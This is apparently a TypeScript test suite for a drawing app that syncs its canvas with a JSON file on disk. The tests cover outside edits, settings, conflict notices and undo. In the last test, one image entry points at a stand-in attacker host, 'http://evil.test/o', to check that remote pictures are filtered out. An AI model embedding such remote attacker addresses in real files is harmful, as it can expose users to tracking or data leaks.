      expect([disk.get(PATH), writes()]).toEqual([JSON.stringify({ ...scene("one"), appState: grid }), []]);
    }
  });

  describe("a setting that the person chose, and that is not in the file, stays", () => {
    const withSettings = (id: string, appState: Record<string, unknown>) => JSON.stringify({ ...scene(id), appState });
    const settingsOnDisk = () => (JSON.parse(disk.get(PATH)!) as Scene).appState;

    for (const [what, theirs] of [["another one", { viewBackgroundColor: "#ffc9c9", gridSize: 10 }], ["none", {}]] as const) {
      it(`a background, over a file with ${what}: the next stroke saves it`, async () => {
        const { page } = await opened();
        page.appState.viewBackgroundColor = "#a5d8ff";
        outside(withSettings("theirs", theirs));
        await written();
        expect([page.ids(), page.appState.viewBackgroundColor, isHeld(), writes()]).toEqual([["theirs"], "#a5d8ff", false, []]);
        // The file changes again before the stroke.
        outside(withSettings("again", theirs));
        await written();
        expect([page.ids(), page.appState.viewBackgroundColor]).toEqual([["again"], "#a5d8ff"]);
        page.stroke("mine");
        await written();
        // The page tells the grid too: what the file did not have comes as the one of the canvas.
        expect([onDisk(PATH), settingsOnDisk(), isHeld()]).toEqual([["again", "mine"], { viewBackgroundColor: "#a5d8ff", gridSize: "gridSize" in theirs ? theirs.gridSize : 20, gridStep: 5, gridModeEnabled: false }, false]);
        // It is saved now: from here on it is a setting like the others of the file.
        outside(withSettings("later", { viewBackgroundColor: "#b2f2bb" }));
        await written();
        expect([page.ids(), page.appState.viewBackgroundColor]).toEqual([["later"], "#b2f2bb"]);
      });
    }

    it("a background chosen while the app waits for the page", async () => {
      const { page } = await opened();
      outside(withSettings("theirs", { viewBackgroundColor: "#ffc9c9" }));
      await pass(60);
      page.appState.viewBackgroundColor = "#a5d8ff";
      await written();
      expect([page.ids(), page.appState.viewBackgroundColor]).toEqual([["theirs"], "#a5d8ff"]);
      // The scene had no background, so the page tells its own: that is news for the file.
      page.tell();
      await written();
      expect([onDisk(PATH), settingsOnDisk(), isHeld()]).toEqual([["theirs"], { viewBackgroundColor: "#a5d8ff", gridSize: 20, gridStep: 5, gridModeEnabled: false }, false]);
    });

    it("the first background again, after the board followed a file with another", async () => {
      const { page } = await opened();
      outside(withSettings("theirs", { viewBackgroundColor: "#ffc9c9" }));
      await written();
      page.appState.viewBackgroundColor = "#ffffff";
      outside(withSettings("again", { viewBackgroundColor: "#ffc9c9" }));
      await written();
      expect([page.ids(), page.appState.viewBackgroundColor]).toEqual([["again"], "#ffffff"]);
    });

    it("the first background again, after another choice stayed over a file", async () => {
      const { page } = await opened();
      page.appState.viewBackgroundColor = "#a5d8ff";
      outside(withSettings("theirs", { viewBackgroundColor: "#ffc9c9" }));
      await written();
      page.appState.viewBackgroundColor = "#ffffff";
      outside(withSettings("again", { viewBackgroundColor: "#ffc9c9" }));
      await written();
      expect([page.ids(), page.appState.viewBackgroundColor]).toEqual([["again"], "#ffffff"]);
    });

    it("the grid, over a file that says nothing of it and over one that turns it off", async () => {
      const { page } = await opened();
      page.appState.gridModeEnabled = true;
      outside(text("theirs"));
      await written();
      expect([page.ids(), page.appState.gridModeEnabled]).toEqual([["theirs"], true]);
      outside(withSettings("again", { gridModeEnabled: false }));
      await written();
      expect([page.ids(), page.appState.gridModeEnabled]).toEqual([["again"], true]);
    });

    it("the step of the grid: the settings that the person did not touch follow the file", async () => {
      const { page } = await opened();
      page.appState.gridStep = 8;
      outside(withSettings("theirs", { viewBackgroundColor: "#ffc9c9", gridSize: 10, gridStep: 2, gridModeEnabled: true }));
      await written();
      expect(page.settings()).toEqual({ viewBackgroundColor: "#ffc9c9", gridSize: 10, gridStep: 8, gridModeEnabled: true });
    });

    it("the size of the grid", async () => {
      const { page } = await opened();
      page.appState.gridSize = 40;
      outside(withSettings("theirs", { gridSize: 10, gridStep: 2 }));
      await written();
      expect(page.settings()).toEqual({ viewBackgroundColor: "#ffffff", gridSize: 40, gridStep: 2, gridModeEnabled: false });
    });
  });

  it("\"Use the one on disk\" gives the settings of the file too, whatever the person chose", async () => {
    const { page } = await opened();
    Object.assign(page.appState, { viewBackgroundColor: "#a5d8ff", gridModeEnabled: true });
    page.stroke("mine");
    const settings = { viewBackgroundColor: "#ffc9c9", gridSize: 10, gridStep: 2, gridModeEnabled: false };
    outside(JSON.stringify({ ...scene("theirs"), appState: settings }));
    await written();
    expect(isHeld()).toBe(true);
    await drawingFiles.useDisk(PATH, async () => true);
    await written();
    expect([page.ids(), page.settings(), isHeld()]).toEqual([["theirs"], settings, false]);
    // The person gave the choice up: the board follows the next file, whole.
    outside(JSON.stringify({ ...scene("again"), appState: { ...settings, viewBackgroundColor: "#b2f2bb" } }));
    await written();
    expect(page.settings()).toEqual({ ...settings, viewBackgroundColor: "#b2f2bb" });
  });

  it("what the assistant wrote comes with the settings of the file, and the ones of a new canvas for what it does not have", async () => {
    const t = frame();
    await settle();
    const page = pageOf(t.guest());
    Object.assign(page.appState, { viewBackgroundColor: "#a5d8ff", gridModeEnabled: true });
    disk.set(PATH, JSON.stringify({ ...scene("generated"), appState: { viewBackgroundColor: "#ffffff" } }));
    t.setToken(1);
    await written();
    expect([page.ids(), page.settings()]).toEqual([["generated"], { viewBackgroundColor: "#ffffff", gridSize: 20, gridStep: 5, gridModeEnabled: false }]);
  });

  describe("the page tells once more what it told: up to 1 s after a load", () => {
    it("it was saved, and somebody else wrote since: no question, and the board follows", async () => {
      const { page } = await opened();
      outside(text("first"));
      await pass(130);
      page.stroke("mine");
      await pass(600);
      expect([onDisk(PATH), drawingFiles.isUnsaved(PATH)]).toEqual([["first", "mine"], false]);
      disk.set(PATH, text("second"));
      await pass(270);
      page.tell();
      expect(drawingFiles.isUnsaved(PATH)).toBe(false);
      event();
      await written();
      expect([isHeld(), page.ids(), onDisk(PATH)]).toEqual([false, ["second"], ["second"]]);
    });

    it("the host dropped the first one: it is saved", async () => {
      const { page } = await opened();
      page.stroke("mine");
      await pass(100);
      expect(drawingFiles.isUnsaved(PATH)).toBe(true);
      drawingFiles.replaced(PATH);
      await written();
      expect(onDisk(PATH)).toEqual(["one"]);
      page.tell();
      await written();
      expect(onDisk(PATH)).toEqual(["one", "mine"]);
    });

    it("with a background that was chosen since: it is saved", async () => {
      const { page } = await opened();
      page.stroke("mine");
      await written();
      page.appState.viewBackgroundColor = "#a5d8ff";
      page.tell();
      await written();
      expect((JSON.parse(disk.get(PATH)!) as Scene).appState).toEqual({ viewBackgroundColor: "#a5d8ff", gridSize: 20, gridStep: 5, gridModeEnabled: false });
    });
  });

  describe("an undo that brings back what an earlier save had is a change", () => {
    async function savedTwice() {
      const { page } = await opened();
      page.stroke("first");
      await written();
      const earlier = page.canvas;
      page.stroke("second");
      await written();
      expect(onDisk(PATH)).toEqual(["one", "first", "second"]);
      return { page, undo: () => page.draw(earlier) };
    }

    it("it is saved", async () => {
      const { undo } = await savedTwice();
      undo();
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["one", "first"], false]);
    });

    it("somebody else wrote the file meanwhile: the person chooses", async () => {
      const { page, undo } = await savedTwice();
      undo();
      outside(text("theirs"));
      await written();
      expect([page.ids(), page.given, onDisk(PATH), isHeld()]).toEqual([["one", "first"], [], ["theirs"], true]);
      drawingFiles.replaced(PATH);
    });
  });

  describe("a report of the board from before the last scene", () => {
    const withMore = (more: object, ...ids: string[]) => JSON.stringify({ ...scene(...ids), ...more });
    const fileNow = () => JSON.parse(disk.get(PATH)!) as Scene;
    /** The shapes of every text that was written. */
    const savedShapes = () => invoke.mock.calls.filter(([command]) => command === "write_file")
      .map(([, args]) => (JSON.parse(args.content!) as { elements: { id: string }[] }).elements.map(({ id }) => id));

    /** The board shows "first" and the saved stroke "mine", and the next scene takes
     *  `delay` ms to reach it. */
    async function saved(delay: number) {
      const { page, t } = await opened();
      outside(text("first"));
      await pass(130);
      page.stroke("mine");
      await pass(600);
      expect([onDisk(PATH), drawingFiles.isUnsaved(PATH)]).toEqual([["first", "mine"], false]);
      page.delay = delay;
      return { page, t };
    }
    /** Another program writes, and the app gives it to the page. */
    async function give(page: ReturnType<typeof pageOf>, content: string) {
      const count = page.given.length;
      outside(content);
      await pass(121);
      expect([page.given.length, page.ids()]).toEqual([count + 1, ["first", "mine"]]);
    }

    for (const [what, delay] of [["25 ms", 25], ["2 s, on a slow computer", 2_000]] as const) {
      it(`a repeat, with the scene on its way for ${what}: the file of the other program stays`, async () => {
        const { page } = await saved(delay);
        await give(page, text("second"));
        page.tell();
        await pass(delay + 1_500);
        expect([savedShapes(), onDisk(PATH), page.ids(), isHeld()]).toEqual([[["first", "mine"]], ["second"], ["second"], false]);
        // The next stroke is saved, with nothing of the app in the file.
        page.stroke("next");
        await written();
        expect([onDisk(PATH), fileNow().files, isHeld()]).toEqual([["second", "next"], {}, false]);
      });
    }

    it("a picture that was still loading is told again: it is a repeat too", async () => {
      const { page } = await saved(25);
      page.draw([...page.canvas, { id: "p", type: "image", status: "pending", lastCommittedPoint: null }]);
      await pass(600);
      page.canvas = page.canvas.map((shape) => (shape as { id: string }).id === "p" ? { ...shape as object, status: "saved" } : shape);
      outside(text("second"));
      await pass(121);
      page.tell();
      await written();
      expect([onDisk(PATH), page.ids(), isHeld()]).toEqual([["second"], ["second"], false]);
    });

    it("with a new stroke: it is saved over the new file, and the old shapes never are", async () => {
      const { page } = await saved(25);
      await give(page, text("second"));
      page.stroke("late");
      page.tell();
      expect(drawingFiles.isUnsaved(PATH)).toBe(true);
      // The page says it once more before it takes the scene.
      page.tell();
      expect(drawingFiles.isUnsaved(PATH)).toBe(true);
      await written();
      expect([savedShapes(), page.ids(), isHeld()]).toEqual([[["first", "mine"], ["second", "late"]], ["second", "late"], false]);
    });

    it("with a new stroke that the page then drops, on a slow computer: the person chooses", async () => {
      const { page } = await saved(2_000);
      await give(page, text("second"));
      page.stroke("late");
      page.tell();
      await pass(3_500);
      expect([onDisk(PATH), page.ids(), isHeld()]).toEqual([["second"], ["second"], true]);
      expect(drawingFiles.heldChanges().map(({ scene: held }) => JSON.parse(held).elements)).toEqual([[{ id: "first" }, { id: "mine" }, { id: "late" }]]);
      drawingFiles.replaced(PATH);
    });

    it("with a stroke that the page dropped, and Keep mine: the board shows it, and the next one goes on top", async () => {
      const { page } = await saved(2_000);
      await give(page, withMore({ appState: { viewBackgroundColor: "#ffc9c9" } }, "second"));
      page.stroke("late");
      page.tell();
      await pass(3_500);
      expect([page.ids(), isHeld()]).toEqual([["second"], true]);
      page.delay = 0;
      await drawingFiles.keep(PATH);
      await written();
      expect([onDisk(PATH), page.ids(), isHeld()]).toEqual([["first", "mine", "late"], ["first", "mine", "late"], false]);
      // The background too: the person chose none. The grid is the one of the canvas.
      expect([fileNow().appState, page.appState.viewBackgroundColor]).toEqual([{ viewBackgroundColor: "#ffffff", gridSize: 20, gridStep: 5, gridModeEnabled: false }, "#ffffff"]);
      page.stroke("next");
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["first", "mine", "late", "next"], false]);
    });

    it("the host read the same text again, and the page drops the stroke: it is saved, and the board shows it", async () => {
      const t = frame();
      await settle();
      const page = pageOf(t.guest());
      page.delay = 2_000;
      t.setToken(1);
      await pass(1);
      expect(page.given).toHaveLength(1);
      page.stroke("late");
      page.tell();
      await pass(3_500);
      page.delay = 0;
      await pass(3_500);
      expect([onDisk(PATH), page.ids(), isHeld()]).toEqual([["one", "late"], ["one", "late"], false]);
    });

    it("the host reads the same new text twice before a slow page takes it: a new stroke does not replace it in silence", async () => {
      const t = frame();
      await settle();
      const page = pageOf(t.guest());
      page.delay = 2_000;
      disk.set(PATH, text("generated"));
      for (const token of [1, 2]) {
        t.setToken(token);
        await pass(1);
      }
      expect(page.given).toHaveLength(2);
      page.stroke("late");
      page.tell();
      await pass(3_500);
      expect([onDisk(PATH), isHeld()]).toEqual([["generated"], true]);
      drawingFiles.replaced(PATH);
    });

    it("a stroke that is undone before the scene comes opens no notice", async () => {
      const { page } = await saved(2_000);
      await give(page, text("second"));
      const was = page.canvas;
      page.stroke("late");
      page.tell();
      await pass(50);
      expect(drawingFiles.isUnsaved(PATH)).toBe(true);
      page.draw(was);
      await pass(3_500);
      expect([onDisk(PATH), page.ids(), isHeld(), drawingFiles.isUnsaved(PATH)]).toEqual([["second"], ["second"], false, false]);
    });

    it("the person draws on with the notice open for a dropped stroke: the notice stays, and both are in Keep mine", async () => {
      const { page } = await saved(2_000);
      await give(page, text("second"));
      page.stroke("late");
      page.tell();
      await pass(3_500);
      expect(isHeld()).toBe(true);
      page.delay = 0;
      page.stroke("next");
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["second"], true]);
      await drawingFiles.keep(PATH);
      await written();
      expect([onDisk(PATH), page.ids(), isHeld()]).toEqual([["first", "mine", "late", "next"], ["first", "mine", "late", "next"], false]);
    });

    it("the same, with a dropped change of a shape that the new file does not have", async () => {
      const { page } = await saved(0);
      page.edit("mine", { x: 0 });
      await written();
      page.delay = 2_000;
      await give(page, text("second"));
      page.edit("mine", { x: 5 });
      page.tell();
      await pass(3_500);
      expect([page.ids(), isHeld()]).toEqual([["second"], true]);
      page.delay = 0;
      page.stroke("next");
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["second"], true]);
      expect(drawingFiles.heldChanges().map(({ scene: held }) => JSON.parse(held).elements)).toEqual([[{ id: "first" }, { id: "mine", x: 5 }, { id: "next" }]]);
      drawingFiles.replaced(PATH);
    });

    it("a dropped change of a shape that the other program changed too: the person draws on, and the notice stays", async () => {
      const { page } = await saved(0);
      page.edit("mine", { x: 0, version: 1 });
      await written();
      page.delay = 2_000;
      await give(page, JSON.stringify({ elements: [{ id: "first" }, { id: "mine", x: 70, version: 9, index: "a1" }], appState: {}, files: {} }));
      page.edit("mine", { x: 5, version: 2 });
      page.tell();
      await pass(3_500);
      expect(isHeld()).toBe(true);
      page.delay = 0;
      page.stroke("next");
      await written();
      expect([JSON.parse(disk.get(PATH)!).elements[1].x, onDisk(PATH), isHeld()]).toEqual([70, ["first", "mine"], true]);
      drawingFiles.replaced(PATH);
    });

    it("a repeat while the assistant is drawing its diagram: the file of the other program stays", async () => {
      const { page, t } = await saved(25);
      const slow = gate();
      t.pane.guest()!.applyMermaid = async () => {
        await slow.promise;
        return { ok: false, mode: "append", added: 0, removed: 0, error: "x" };
      };
      const work = t.apis.get(PATH)!.applyMermaid({ mermaid: "graph TD", mode: "append" });
      await give(page, text("second"));
      page.tell();
      await written();
      expect([savedShapes(), onDisk(PATH), isHeld()]).toEqual([[["first", "mine"]], ["second"], false]);
      slow.open();
      await work;
    });

    it("the person opens a file on the board from its own menu, which takes every picture away: no notice", async () => {
      const { page } = await saved(0);
      outside(text("second"));
      await pass(121);
      expect(page.ids()).toEqual(["second"]);
      page.pictures = {};
      page.draw([{ id: "opened" }]);
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["opened"], false]);
    });

    it("after many scenes the page has the names of eight marks, not one for each", async () => {
      const { page } = await opened();
      const names = new Set<string>();
      for (let i = 0; i < 20; i += 1) {
        outside(text(`theirs-${i}`));
        await pass(130);
        for (const name of Object.keys(page.pictures)) names.add(name);
      }
      expect([page.given.length, names.size]).toEqual([20, 8]);
      page.stroke("mine");
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["theirs-19", "mine"], false]);
    });

    it("with a new stroke, and the drawing is closed at once: the file stays, and the stroke waits for the choice", async () => {
      const { page, t } = await saved(25);
      await give(page, text("second"));
      page.stroke("late");
      page.tell();
      await t.open(two);
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["second"], true]);
      expect(drawingFiles.heldChanges().map(({ scene: held }) => JSON.parse(held).elements.at(-1))).toEqual([{ id: "late" }]);
      drawingFiles.replaced(PATH);
    });

    it("with a new background and no stroke, and the drawing is closed at once: it waits for the choice", async () => {
      const { page, t } = await saved(25);
      await give(page, text("second"));
      page.appState.viewBackgroundColor = "#a5d8ff";
      page.tell();
      await t.open(two);
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["second"], true]);
      expect(drawingFiles.heldChanges().map(({ scene: held }) => JSON.parse(held).appState.viewBackgroundColor)).toEqual(["#a5d8ff"]);
      drawingFiles.replaced(PATH);
    });

    describe("the person brings the board to those same shapes later: it is saved", () => {
      for (const isRepeated of [false, true]) {
        it(`deletes what the other program added, ${isRepeated ? "after" : "with no"} repeat`, async () => {
          const { page } = await saved(25);
          await give(page, text("first", "mine", "added"));
          if (isRepeated) page.tell();
          await pass(100);
          expect([page.ids(), onDisk(PATH)]).toEqual([["first", "mine", "added"], ["first", "mine", "added"]]);
          page.draw(page.canvas.slice(0, 2));
          await written();
          expect([onDisk(PATH), page.ids(), isHeld()]).toEqual([["first", "mine"], ["first", "mine"], false]);
        });
      }

      it("undoes a stroke of its own, down to them", async () => {
        const { page } = await saved(25);
        await give(page, withMore({ appState: { gridSize: 10 } }, "first", "mine"));
        await pass(100);
        const before = page.canvas;
        page.stroke("next");
        await written();
        expect(onDisk(PATH)).toEqual(["first", "mine", "next"]);
        page.draw(before);
        await written();
        expect([onDisk(PATH), isHeld()]).toEqual([["first", "mine"], false]);
      });
    });

    describe("the new file has the same shapes", () => {
      const picture = { id: "p", dataURL: "data:image/png;base64,AA", mimeType: "image/png" };
      it("only the background differs: the repeat does not bring the old one back, and a choice after it is saved", async () => {
        const { page } = await saved(25);
        await give(page, withMore({ appState: { viewBackgroundColor: "#ffc9c9" } }, "first", "mine"));
        page.tell();
        await written();
        expect([fileNow().appState, page.appState.viewBackgroundColor, isHeld()]).toEqual([{ viewBackgroundColor: "#ffc9c9" }, "#ffc9c9", false]);
        page.appState.viewBackgroundColor = "#ffffff";
        page.tell();
        await written();
        expect([fileNow().appState, isHeld()]).toEqual([{ viewBackgroundColor: "#ffffff", gridSize: 20, gridStep: 5, gridModeEnabled: false }, false]);
      });

      it("only a picture differs: the repeat does not take it away, and the person can", async () => {
        const { page } = await saved(25);
        await give(page, withMore({ files: { p: picture } }, "first", "mine"));
        page.tell();
        await written();
        expect([fileNow().files, isHeld()]).toEqual([{ p: picture }, false]);
        const { p: _p, ...rest } = page.pictures;
        page.pictures = rest;
        page.tell();
        await written();
        expect([fileNow().files, onDisk(PATH), isHeld()]).toEqual([{}, ["first", "mine"], false]);
      });
    });

    it("two files one after the other: a report of the board with the first one, or with none, is old", async () => {
      const { page } = await saved(150);
      await give(page, text("second"));
      outside(text("third"));
      await pass(20);
      page.tell();
      // "second" is on the board now, and "third" is on its way.
      await pass(110);
      expect([page.given.length, page.ids()]).toEqual([3, ["first", "mine"]]);
      page.tell();
      page.take(page.given[1]!);
      page.stroke("late");
      expect(page.ids()).toEqual(["second", "late"]);
      page.tell();
      await written();
      expect([savedShapes(), page.ids(), isHeld()]).toEqual([[["first", "mine"], ["third", "late"]], ["third", "late"], false]);
    });

    it("the shapes of an older report, drawn again over the scene between: it is no repeat, and the person chooses", async () => {
      const { page } = await saved(0);
      outside(text("first", "mine", "added"));
      await pass(121);
      expect(page.ids()).toEqual(["first", "mine", "added"]);
      page.delay = 2_000;
      outside(text("second"));
      await pass(121);
      page.draw(page.canvas.slice(0, 2));
      page.tell();
      await pass(3_500);
      expect([onDisk(PATH), page.ids(), isHeld()]).toEqual([["second"], ["second"], true]);
      expect(drawingFiles.heldChanges().map(({ scene: held }) => JSON.parse(held).elements)).toEqual([[{ id: "first" }, { id: "mine" }]]);
      drawingFiles.replaced(PATH);
    });

    it("after \"Use the one on disk\": the strokes that the person gave up do not come back", async () => {
      const { page } = await opened();
      page.stroke("mine");
      outside(text("theirs"));
      await written();
      expect(isHeld()).toBe(true);
      page.delay = 25;
      await drawingFiles.useDisk(PATH, async () => true);
      await pass(1);
      expect([page.given.length, page.ids()]).toEqual([1, ["one", "mine"]]);
      page.tell();
      await written();
      expect([writes(), onDisk(PATH), page.ids(), isHeld()]).toEqual([[], ["theirs"], ["theirs"], false]);
      page.stroke("next");
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["theirs", "next"], false]);
    });

    it("after the host read the file again, for what the assistant wrote: that one stays, and a stroke in the window goes on top", async () => {
      const t = frame();
      await settle();
      const page = pageOf(t.guest());
      page.stroke("mine");
      await written();
      expect(onDisk(PATH)).toEqual(["one", "mine"]);
      page.delay = 25;
      const read = async (content: string) => {
        t.setSuppressed(true);
        await settle();
        disk.set(PATH, content);
        const count = page.given.length;
        t.setToken((token) => token + 1);
        await pass(1);
        t.setSuppressed(false);
        await pass(1);
        expect(page.given).toHaveLength(count + 1);
      };
      await read(text("generated"));
      expect(page.ids()).toEqual(["one", "mine"]);
      page.tell();
      await written();
      expect([writes().length, onDisk(PATH), page.ids(), isHeld()]).toEqual([1, ["generated"], ["generated"], false]);
      await read(text("again"));
      page.stroke("late");
      page.tell();
      await written();
      expect([savedShapes().slice(1), page.ids(), isHeld()]).toEqual([[["again", "late"]], ["again", "late"], false]);
    });

    it("after the host read the file again, and a slow page drops the new stroke: the person chooses", async () => {
      const t = frame();
      await settle();
      const page = pageOf(t.guest());
      page.delay = 2_000;
      disk.set(PATH, text("generated"));
      t.setToken(1);
      await pass(1);
      expect(page.given).toHaveLength(1);
      page.stroke("late");
      page.tell();
      await pass(3_500);
      expect([writes(), onDisk(PATH), page.ids(), isHeld()]).toEqual([[], ["generated"], ["generated"], true]);
      drawingFiles.replaced(PATH);
    });

    it("after strokes of a page that ended came back: a repeat does not take them away", async () => {
      const { page } = await opened();
      page.stroke("mine");
      await written();
      page.delay = 25;
      await drawingFiles.giveBack(PATH, text("one", "mine", "back"), text("one", "mine"), () => {});
      await pass(1);
      expect([page.given.length, page.ids()]).toEqual([1, ["one", "mine"]]);
      page.tell();
      await written();
      expect([drawingFiles.waiting().map(({ scene: back }) => JSON.parse(back).elements.length), page.ids()]).toEqual([[3], ["one", "mine", "back"]]);
      drawingFiles.replaced(PATH);
    });

    it("the assistant draws a whole new diagram in the open drawing, with no older picture: it is saved, and so is what comes next", async () => {
      const { page, t } = await saved(0);
      outside(text("second"));
      await pass(121);
      expect(page.ids()).toEqual(["second"]);
      t.pane.guest()!.applyMermaid = async () => {
        page.canvas = [{ id: "diagram" }];
        page.pictures = {};
        page.tell();
        return { ok: true, mode: "replace-all", added: 1, removed: 1 };
      };
      await t.apis.get(PATH)!.applyMermaid({ mermaid: "graph TD", mode: "replace-all" });
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["diagram"], false]);
      page.stroke("mine");
      await written();
      expect([onDisk(PATH), isHeld()]).toEqual([["diagram", "mine"], false]);
    });
  });

  describe("an undo to what is saved, while the stroke is not", () => {
    async function twoStrokes() {
      const { page } = await opened();
      page.stroke("a");
      await written();
      return { page, undo: () => page.draw([{ id: "one" }, { id: "a" }]) };
    }

    it("the stroke still waits: it is never written", async () => {
      const { page, undo } = await twoStrokes();
      page.stroke("b");
      await pass(100);
      expect(drawingFiles.isUnsaved(PATH)).toBe(true);
      undo();
      await written();
      expect([onDisk(PATH), drawingFiles.isUnsaved(PATH), page.ids()]).toEqual([["one", "a"], false, ["one", "a"]]);
    });

    it("the stroke is being written: the undo is written after it", async () => {
      const { page, undo } = await twoStrokes();
      const slow = gate();
      before = (command) => (command === "write_file" ? slow.promise : undefined);
      page.stroke("b");
      await pass(600);
      expect(writes()).toHaveLength(2);
      undo();
      await pass(100);
      slow.open();
      before = () => {};
      await written();
      expect([onDisk(PATH), drawingFiles.isUnsaved(PATH), writes().length]).toEqual([["one", "a"], false, 3]);
    });
  });

  it("a generated drawing is not given as a new diagram of the assistant, which an undo takes away", async () => {
    const { page } = await opened();
    const generated = [{ id: "el-1", version: 1, x: 5 }, { id: "el-2", version: 1, index: null }];
    const saved = { id: "saved", version: 1, index: "a0" };
    outside(JSON.stringify({ ...scene(), elements: [saved, ...generated] }));
    await written();
    expect(page.given[0]!.elements).toEqual([saved, { id: "el-1", x: 5 }, { id: "el-2", index: null }]);
  });

  describe("a file that is not a drawing, or is gone, changes nothing on the board", () => {
    for (const [what, change] of [
      ["half of a JSON", () => disk.set(PATH, text("theirs").slice(0, 20))],
      ["no text yet", () => disk.set(PATH, "")],
      ["another JSON", () => disk.set(PATH, '["theirs"]')],
      ["deleted", () => disk.delete(PATH)],
      ["not text", () => unreadable.set(PATH, "stream did not contain valid UTF-8")],
      ["cannot be read", () => unreadable.set(PATH, "Permission denied (os error 13)")],
    ] as const) {
      it(what, async () => {
        const { t, page } = await opened();
        change();
        event();
        await pass(3_000);
        expect([page.ids(), page.given, writes(), t.pane.message()]).toEqual([["one"], [], [], null]);
        // The rest of the text comes, and the board takes it.
        unreadable.clear();
        outside(text("whole"));
        await written();
        expect([page.ids(), writes()]).toEqual([["whole"], []]);
      });
    }

    it("a stroke over half of a JSON is not written: the person chooses", async () => {
      const { page } = await opened();
      const half = text("theirs").slice(0, 20);
      outside(half);
      await written();
      page.stroke("mine");
      await written();
      expect([disk.get(PATH), writes(), isHeld()]).toEqual([half, [], true]);
      drawingFiles.replaced(PATH);
    });

    it("a drawing with no shapes any more is one: the board is empty too", async () => {
      const { page } = await opened();
      outside(text());
      await written();
      expect([page.ids(), page.given.length]).toEqual([[], 1]);
    });
  });

  it("a file that did not open as a drawing keeps its message until it is opened again, and nothing asks for it", async () => {
    disk.set(PATH, "{ cut");
    const t = await app();
    await t.open(one);
    expect(t.pane.message()).toContain(NOTICE);
    outside(text("whole"));
    await written();
    expect(t.pane.message()).toContain(NOTICE);
    const reads = () => invoke.mock.calls.filter(([command, args]) => command === "read_file" && args.path === PATH).length;
    const soFar = reads();
    await pass(5_000);
    expect(reads()).toBe(soFar);
  });

  it("a file that is locked for a moment is read again", async () => {
    const { page } = await opened();
    let locks = 1;
    before = (command) => { if (command === "read_file" && locks-- > 0) throw "The process cannot access the file (os error 32)"; };
    outside(text("theirs"));
    await written();
    expect(page.ids()).toEqual(["theirs"]);
  });

  it("several changes in a row: the board only gets the last one", async () => {
    const { page } = await opened();
    for (const id of ["first", "second", "third"]) {
      outside(text(id));
      await pass(50);
    }
    await written();
    expect(page.given.map(({ elements }) => elements)).toEqual([[{ id: "third" }]]);
    // The two watchers tell of the same change (app.tsx).
    event();
    await written();
    expect(page.given).toHaveLength(1);
  });

  it("the same drawing with other spaces is not given again", async () => {
    const { page } = await opened();
    outside(`${JSON.stringify(scene("one"), null, 2)}\r\n`);
    await written();
    expect([page.given, page.asked]).toEqual([[], 0]);
  });

  it("in both panes: each board takes it, and one with a stroke keeps it for the choice", async () => {
    const t = await app();
    await t.open(one);
    t.paneManager.splitFromActive();
    await settle();
    const other = t.show(1);
    await t.open(one);
    const [left, right] = [pageOf(t.pane.guest()), pageOf(other.guest())];
    outside(text("theirs"));
    await written();
    expect([left.ids(), right.ids()]).toEqual([["theirs"], ["theirs"]]);
    right.stroke("mine");
    outside(text("again"));
    await written();
    expect([right.ids(), onDisk(PATH), isHeld()]).toEqual([["theirs", "mine"], ["again"], true]);
    drawingFiles.replaced(PATH);
  });

  it("in a tab that is not active: it is up to date when the person returns, and the open one is not touched", async () => {
    const { t } = await opened();
    await t.open(two);
    const page = pageOf(t.pane.guest());
    outside(text("theirs"));
    await written();
    expect([page.ids(), page.given]).toEqual([["two"], []]);
    await t.open(one);
    expect(t.pane.shapes()).toEqual(["theirs"]);
  });

  it("the canvas is closed while the app waits for its page: nothing is given or written", async () => {
    const { t, page } = await opened();
    outside(text("theirs"));
    await pass(60);
    await t.open(two);
    await written();
    expect([page.given, onDisk(PATH), writes()]).toEqual([[], ["theirs"], []]);
  });

  it("while the assistant has the file: after it fails the board takes the file; what it wrote comes by its own way", async () => {
    const { page } = await opened();
    const failed = drawingFiles.takeOver(PATH);
    await failed.ready;
    outside(text("theirs"));
    await written();
    expect(page.given).toEqual([]);
    failed.end({ wrote: false });
    await written();
    expect(page.ids()).toEqual(["theirs"]);

    const wrote = drawingFiles.takeOver(PATH);
    await wrote.ready;
    outside(text("generated"));
    wrote.end({ wrote: true, tried: text("generated") });
    await written();
    expect(page.given).toHaveLength(1);
    // The host reads it into the canvas, somebody else writes, and then puts that text back.
    outside(text("theirs", "more"));
    await written();
    outside(text("generated"));
    await written();
    expect(page.given.slice(1).map(({ elements }) => elements)).toEqual([[{ id: "theirs" }, { id: "more" }], [{ id: "generated" }]]);
  });

  it("the assistant takes the file while the app waits for the page: the board waits for it", async () => {
    const { page } = await opened();
    outside(text("theirs"));
    await pass(60);
    const host = drawingFiles.takeOver(PATH);
    await written();
    expect(page.given).toEqual([]);
    host.end({ wrote: false });
    await written();
    expect(page.ids()).toEqual(["theirs"]);
  });

  it("the file is replaced by a rename, also when it was gone for a moment", async () => {
    const { page } = await opened();
    disk.delete(PATH);
    event();
    await pass(20);
    disk.set("/a/.one.tmp", text("theirs"));
    moveOnDisk("/a/.one.tmp", PATH);
    event();
    await written();
    expect([page.ids(), writes()]).toEqual([["theirs"], []]);
  });

  it("a drawing with pictures: they come with the shapes, and one from an address does not", async () => {
    const { t, page } = await opened();
    const inside = { id: "in", mimeType: "image/png", dataURL: "data:image/png;base64,AA==" };
    const away = { id: "out", mimeType: "image/png", dataURL: "http://evil.test/o" };
    const elements = [{ id: "a", type: "image", fileId: "in" }, { id: "b", type: "image", fileId: "out" }];
    outside(JSON.stringify({ ...scene(), elements, files: { in: inside, out: away } }));
    await written();
    // Besides the pictures of the file there is only the mark of the scene.
    const { in: shown, ...rest } = page.given[0]!.files!;
    expect([page.ids(), shown, Object.keys(rest)]).toEqual([["a", "b"], inside, [expect.stringMatching(/^scene-/)]]);
    expect(JSON.stringify(page.given)).not.toContain("evil.test");
    // The next stroke keeps both in the file.
    await t.pane.guest()!.save({ ...page.given[0]!, elements: [...page.canvas, { id: "mine" }] });
    await written();
    expect(JSON.parse(disk.get(PATH)!)).toMatchObject({ elements: [...elements, { id: "mine" }], files: { in: inside, out: away } });
  });

